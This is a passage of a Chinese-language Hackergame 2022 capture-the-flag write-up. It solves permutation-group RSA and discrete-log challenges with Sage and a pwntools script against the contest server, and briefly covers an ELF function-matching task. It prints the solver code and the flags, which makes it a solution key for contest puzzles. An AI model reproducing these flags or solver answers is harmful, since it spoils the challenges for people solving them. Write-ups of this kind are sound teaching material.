cd=med=mord(m)+1=md=e−1(modord(m))\begin{aligned} c^d = m^{ed} = m^{ord(m) + 1} = m \\ d = e^{-1} \pmod{ord(m)} \\ \end{aligned}cd=med=mord(m)+1=md=e−1(modord(m))​

当 eee 为质数时，e−1e^{-1}e−1 一定存在，且 ord(m)=ord(c)ord(m) = ord(c)ord(m)=ord(c)，可以直接用 ord(c)ord(c)ord(c) 来进行计算，求 eee 关于 ord(c)ord(c)ord(c) 的逆元，即可得到 ddd。

```python
def s2n(x): return [int(x) for x in re.findall(r"\-?\d+\.?\d*", x)]

enc_code = '[a, b, ...]'
enc_list = s2n(enc_code)
n = len(enc_list)
e = 65537
An = permutation_group(n)
enc = permutation_element(n, enc_list)
enc_order = enc.order()
d = inverse(e, enc_order)
ans = enc ** d
```

PS: 这里还有一些数学推断可能存在一些错误，欢迎斧正。

**`flag{Pe5mRSA?__1s_s00oo_weak!!!_67f68bda33}`**

### 置换群上的 DH

这道题的话……发现 sage 恰好支持这种表示，于是一把搓：

```python
from sage.all import *
from sage.groups.generic import bsgs

item = open('a.txt', 'r').read()
a = PermutationGroupElement(eval(item))

item = open('b.txt', 'r').read()
b = PermutationGroupElement(eval(item))

ans = bsgs(a, b, (2**32, a.order()))
print(ans)
```

然后写个交互脚本，就可以得到 flag 了。

```python
from pwn import *
import re
import subprocess

context.log_level = 'debug'
token = b'Your token here'

io = remote('ip', 10114)
io.sendlineafter(b'token: ', token)
io.sendlineafter(b'choice: ', b'2')

for _ in range(15):
    io.recvuntil(b'g = ')
    a = io.recvline().strip().decode()
    open('a.txt', 'w').write(a)

    io.recvuntil(b'key = ')
    b = io.recvline().strip().decode()
    open('b.txt', 'w').write(b)

    p = subprocess.Popen(['sage', 'solve2.sage'], stdout=subprocess.PIPE)
    p.wait()

    ans = p.stdout.read().decode().strip()
    io.sendlineafter(b'answer: ', ans.encode())

io.interactive()
```

**`flag{p3mutat1on_gr0up_1s_smooth_dlp_easy_e00cbe098d}`**

### 置换群上的超大离散对数

做完前两题之后基本没看第三问，主要是俩原因，一个是当时有个很想做的 binary（忘了哪一个）于是跑去做了，另一个是看到要构造最大的阶数时候一下子没了思路，搜了搜发现最小公倍数有个数列，觉得有点没头绪，于是去做了其他的（

## 火眼金睛的小 E

小 E 有很多的 ELF 文件，它们里面的函数有点像，能把它们匹配起来吗？

小 A：这不是用 BinDiff 就可以了吗，很简单吧？

### 有手就行

只需要用 IDA 打开、按照函数长度排序、手动对比一下就可以了（）

因为有手就行，而且只会有手就行，那就不多说了（

其他进一步的方法可以看：[官方题解](https://github.com/USTC-Hackergame/hackergame2022-writeups/tree/master/official/%E7%81%AB%E7%9C%BC%E9%87%91%E7%9D%9B%E7%9A%84%E5%B0%8F%20E) 和 [mcfx](https://mcfx.us/posts/2022-10-29-hackergame-2022-writeup/#%E7%81%AB%E7%9C%BC%E9%87%91%E7%9D%9B%E7%9A%84%E5%B0%8F%20E)

**`flag{easy_to_use_bindiff_1b554718d8}`**

---

未完待续… [Hackergame 2022 Writeup 0x02](/posts/2022/f8551307/)
